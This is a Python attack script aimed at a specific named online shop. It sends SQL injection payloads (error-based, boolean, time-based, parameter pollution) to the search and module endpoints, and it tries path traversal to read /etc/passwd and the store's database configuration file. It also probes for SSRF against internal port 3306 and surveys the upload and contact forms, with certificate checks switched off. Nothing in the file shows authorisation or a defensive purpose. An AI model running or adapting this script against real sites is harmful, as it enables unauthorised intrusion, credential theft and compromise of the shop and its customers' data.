#!/usr/bin/env python3
import sys, json, time, ssl, urllib.request, urllib.parse, http.cookiejar, re, os

MODE = sys.argv[1] if len(sys.argv) > 1 else 'sql'
BASE = 'https://subsonic.com'
UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36'
CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE
CJ = http.cookiejar.CookieJar()
OP = urllib.request.build_opener(
    urllib.request.HTTPCookieProcessor(CJ),
    urllib.request.HTTPSHandler(context=CTX))
OP.addheaders = [('User-Agent', UA), ('Accept', 'text/html,application/xhtml+xml,*/*')]

ERRMARK = re.compile(r'(SQLSTATE|You have an error|mysqli|SQL syntax|Warning: |Fatal error|Uncaught|Stack trace|Doctrine|PDOException|syntax error|XPATH|extractvalue|Duplicate entry)', re.I)

def req(label, method, url, data=None, hdrs=None, timeout=25, raw=False):
    t0 = time.time()
    body = None
    if data is not None and not raw:
        data = urllib.parse.urlencode(data, doseq=True).encode()
    if raw and isinstance(data, str):
        data = data.encode()
    r = urllib.request.Request(url, data=data, method=method)
    for k, v in (hdrs or {}).items():
        r.add_header(k, v)
    code = -1; n = 0; txt = ''; loc = ''
    try:
        with OP.open(r, timeout=timeout) as resp:
            code = resp.status; txt = resp.read().decode('utf-8', 'replace'); n = len(txt)
            loc = resp.headers.get('Location', '') or ''
    except urllib.error.HTTPError as e:
        code = e.code; txt = e.read().decode('utf-8', 'replace'); n = len(txt)
        loc = e.headers.get('Location', '') or ''
    except Exception as e:
        txt = 'EXC:%s' % e; n = -1
    el = time.time() - t0
    marks = sorted(set(m.group(0)[:40] for m in ERRMARK.finditer(txt)))
    snippet = ''
    if marks:
        m = ERRMARK.search(txt)
        snippet = txt[max(0, m.start()-160):m.start()+320].replace('\n', ' ')
    print(json.dumps({'label': label, 'm': method, 'u': url[:300], 'code': code, 'len': n,
                      'sec': round(el, 2), 'loc': loc[:120], 'marks': marks, 'snip': snippet}))
    return code, txt, el

SQL = {
 'q':      lambda p: '%s/fr/recherche?s=%s' % (BASE, urllib.parse.quote(p, safe='')),
 'qs':     lambda p: '%s/fr/recherche?controller=search&s=%s' % (BASE, urllib.parse.quote(p, safe='')),
 'facet':  lambda p: '%s/fr/7-chaises-gaming?%%71=%s' % (BASE, urllib.parse.quote(p, safe='')),
 'idx':    lambda p: '%s/index.php?controller=search&s=%s' % (BASE, urllib.parse.quote(p, safe='')),
}

def sqlmode():
    # baseline then payloads on the four search sinks
    base_payloads = ['gaming', "gaming'", "gaming' AND '1'='1", "gaming' AND '1'='2",
                     "gaming' AND EXTRACTVALUE(1,CONCAT(0x7e,version()))-- -",
                     "gaming' AND SLEEP(4)-- -"]
    for sink in ['q', 'qs', 'facet', 'idx']:
        fn = SQL[sink]
        req('BASE/%s' % sink, 'GET', fn('gaming'))
        for p in base_payloads[1:]:
            req('%s:%s' % (sink, p[:38]), 'GET', fn(p), timeout=35)
    # double-encoded quote / HPP / POST variants
    req('q:doubleenc', 'GET', '%s/fr/recherche?s=gaming%%2527' % BASE)
    req('q:hpp', 'GET', '%s/fr/recherche?s=gaming&s=gaming%%27' % BASE)
    req('search:POST', 'POST', '%s/fr/recherche' % BASE, {'s': "gaming' AND SLEEP(4)-- -"}, timeout=35)
    # productcomments ajax
    req('pc:base', 'GET', '%s/module/productcomments/CommentGrade?id_products[]=890' % BASE)
    req('pc:quote', 'GET', '%s/module/productcomments/CommentGrade?id_products[]=890%%27' % BASE)
    req('pc:bool', 'GET', '%s/module/productcomments/CommentGrade?id_products[]=890%%27%%20AND%%20%%271%%27=%%272' % BASE)
    # leoajax / crossselling ajax probes
    for u in ['/modules/leocustomajax/leoajax.php?rand=1',
              '/modules/leocustomajax/leoajax.php?rand=1&id_product=1',
              '/modules/crossselling/ajax.php?id_product=1',
              '/modules/crossselling/crossselling-ajax.php?id_product=1']:
        req('probe:' + os.path.basename(u), 'GET', BASE + u)
    # paypal ajax with injection in numeric param
    req('pp:base', 'GET', '%s/modules/paypal/express_checkout/ajax.php?get_qty=1&id_product=171' % BASE)
    req('pp:inj', 'GET', '%s/modules/paypal/express_checkout/ajax.php?get_qty=1&id_product=171%%27' % BASE)

def modmode():
    # module ajax endpoints with POST bodies and query injection
    posts = [
      ('ce:ajax-empty', '/modules/creativeelements/ajax', {}),
      ('ce:ajax-act', '/modules/creativeelements/ajax', {'action': 'get_widgets'}),
      ('ce:ajax-tpl', '/modules/creativeelements/ajax', {'action': 'get_template', 'template_id': "1'"}),
      ('pgdpr', '/module/psgdpr/FrontAjaxGdpr', {'action': 'getData'}),
      ('sendtofriend', '/modules/sendtoafriend/sendtoafriend_ajax.php', {'id_product': "1'"}),
      ('eicaptcha', '/modules/eicaptcha/eicaptcha-ajax.php', {'action': 'check'}),
      ('lgconsultas', '/fr/module/lgconsultas/responses', {'id': "1'"}),
      ('lgconsultas:q', '/fr/module/lgconsultas/responses?id=1%27', None),
      ('phcompat', '/gb/module/phcompatlogos/render?ajax=1&ids=890%27', None),
      ('cdc', '/fr/module/cdc_googletagmanager/async?action=user', None),
    ]
    for lab, path, data in posts:
        if data is None:
            req(lab, 'GET', BASE + path)
        else:
            req(lab, 'POST', BASE + path, data)
    # LFI / traversal on download-file and template params
    lfis = [
      '/download-file.php?filename=../../app/config/parameters.php',
      '/download-file.php?filename=../../../../etc/passwd',
      '/download-file.php?filename=../../app/config/parameters.yml',
      '/download-file.php?filename=..%2f..%2fapp%2fconfig%2fparameters.php',
      '/download-file.php?filename=../../var/cache/prod/appParameters.php',
      '/index.php?controller=download-file&filename=../../app/config/parameters.php',
      '/index.php?filename=../../app/config/parameters.php',
      '/fr/index.php?controller=product&filename=../../app/config/parameters.php',
      '/download-file.php?filename=/etc/passwd',
      '/download-file.php?filename=....//....//app/config/parameters.php',
    ]
    for u in lfis:
        req('lfi:' + u.split('?', 1)[1][:50], 'GET', BASE + u)
    # upload / forms reconnaissance (product customization + contact) 
    c, txt, _ = req('prod:page', 'GET', BASE + '/fr/7-chaises-gaming')
    if txt:
        for kw in ['customization', 'fileUpload', 'name="file', 'contact-form', 'upload']:
            if kw in txt:
                print(json.dumps({'label': 'prod:kw', 'kw': kw, 'n': txt.count(kw)}))
    req('contact:page', 'GET', BASE + '/fr/nous-contacter')
    req('register:page', 'GET', BASE + '/fr/inscription')
    # SSRF-ish probes on endpoints that take a url parameter
    for u in ['/modules/mondialrelay/ajax.php?url=http://127.0.0.1:3306/',
              '/module/mondialrelay/ajax?url=http://127.0.0.1:3306/',
              '/modules/upsell/ajax.php?url=http://127.0.0.1:3306/',
              '/fr/module/blockwishlist/mywishlist']:
        req('ssrf:' + u[:60], 'GET', BASE + u)

if MODE == 'sql':
    sqlmode()
else:
    modmode()
print('=== END %s ===' % MODE)
